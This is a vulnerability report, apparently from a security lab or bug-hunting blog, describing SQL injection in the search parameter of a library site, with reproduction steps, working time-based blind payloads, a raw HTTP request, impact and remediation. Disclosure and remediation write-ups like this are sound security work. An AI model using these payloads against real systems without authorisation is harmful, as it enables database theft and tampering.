---
title: "SQL Injection – GET Parameter (q) in Search Functionality at library.pwnedbox.site"
date: 2026-11-15
slug: "library"
categories: ["SQL Injection"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "SQL Injection – GET Parameter ( ) in Search Functionality at Description Affected URL: https://library.pwnedbox.site/ A SQL Injection vulnerability exists in the GET parameter of the book search..."
summary: "SQL Injection – GET Parameter ( ) in Search Functionality at Description Affected URL: https://library.pwnedbox.site/ A SQL Injection vulnerability exists in the GET parameter of the book search..."
ShowToc: true
TocOpen: false
---
SQL Injection – GET Parameter (`q`) in Search Functionality at `library.pwnedbox.site`

## Description
**Affected URL:** https://library.pwnedbox.site/
A SQL Injection vulnerability exists in the `q` GET parameter of the book search functionality at `https://library.pwnedbox.site/index.php`. The search input is directly embedded into a MariaDB `LIKE` query without sanitization, enabling both error-based and time-based blind SQL injection. The error message also partially discloses the underlying query structure, revealing the application uses a `SELECT * FROM` with `LIKE` and `ORDER BY` clauses.

**Affected Parameter:** `q` (GET)  
**Method:** GET  
**Injection Point:** Search bar (book/category search)  
**Backend Database:** MariaDB  
**Server Stack:** LAMPP  
**Vulnerable File:** `/opt/lampp/htdocs/subdomains/library/index.php`

## Steps to Reproduce
1. Navigate to `https://library.pwnedbox.site` and enter any search term in the search bar.
2. Append a single quote to trigger a SQL error:
   ```
   https://library.pwnedbox.site/index.php?q=asdf'
   ```
   → Application returns a fatal SQL error leaking the DB engine, full server path, partial query, and line number.

3. Inject a time-based blind payload via Burp Repeater:
   ```
   GET /index.php?q=1'XOR(94102*if(now()=sysdate(),sleep(5),0))XOR'Z HTTP/2
   Host: library.pwnedbox.site
   ```
   → Response delayed by ~5 seconds, confirming blind SQL injection.

4. Confirm with 10-second sleep via Burp Intruder:
   ```
   q=1'XOR(94102*if(now()=sysdate(),sleep(10),0))XOR'Z
   ```
   → Response time: **10,390 ms** (10-second delay confirmed).

5. Confirm arithmetic execution with multiplied sleep:
   ```
   q='XOR(if(now()=sysdate(),sleep(5*5),0))OR'
   ```
   → Request timed out (25-second sleep confirmed).

## POC (Proof of Concept)
![](poc1.png)
![](poc2.png)
![](poc3.png)
![](poc4.png)

## Impact
- **Full Database Exfiltration** – All book records, user data, and credentials can be extracted via blind techniques.
- **Query Structure Disclosed** – Error reveals the `LIKE`/`ORDER BY` query pattern across multiple columns, enabling targeted UNION-based attacks to dump data directly.
- **Inventory Manipulation** – Attacker could modify or delete book/product records (INSERT/UPDATE/DELETE) if stacked queries are supported.
- **Verbose Error Disclosure** – Stack trace exposes internal paths and partial query logic, lowering the bar for further exploitation.

## Remediation
1. **Use Prepared Statements** – Parameterize all queries; never interpolate user input into `LIKE` clauses.
   ```php
   $term = '%' . $_GET['q'] . '%';
   $stmt = $pdo->prepare("SELECT * FROM books WHERE title LIKE ? OR category LIKE ? ORDER BY id ASC");
   $stmt->execute([$term, $term]);
   ```

2. **Validate Input** – Sanitize and limit search input length; reject or strip special SQL characters.

3. **Suppress Error Messages** – Set `display_errors = Off` in `php.ini` to prevent query structure and path leakage in production.

4. **Least Privilege DB User** – Application DB account should only hold `SELECT/INSERT/UPDATE/DELETE` — no `FILE` or admin privileges.
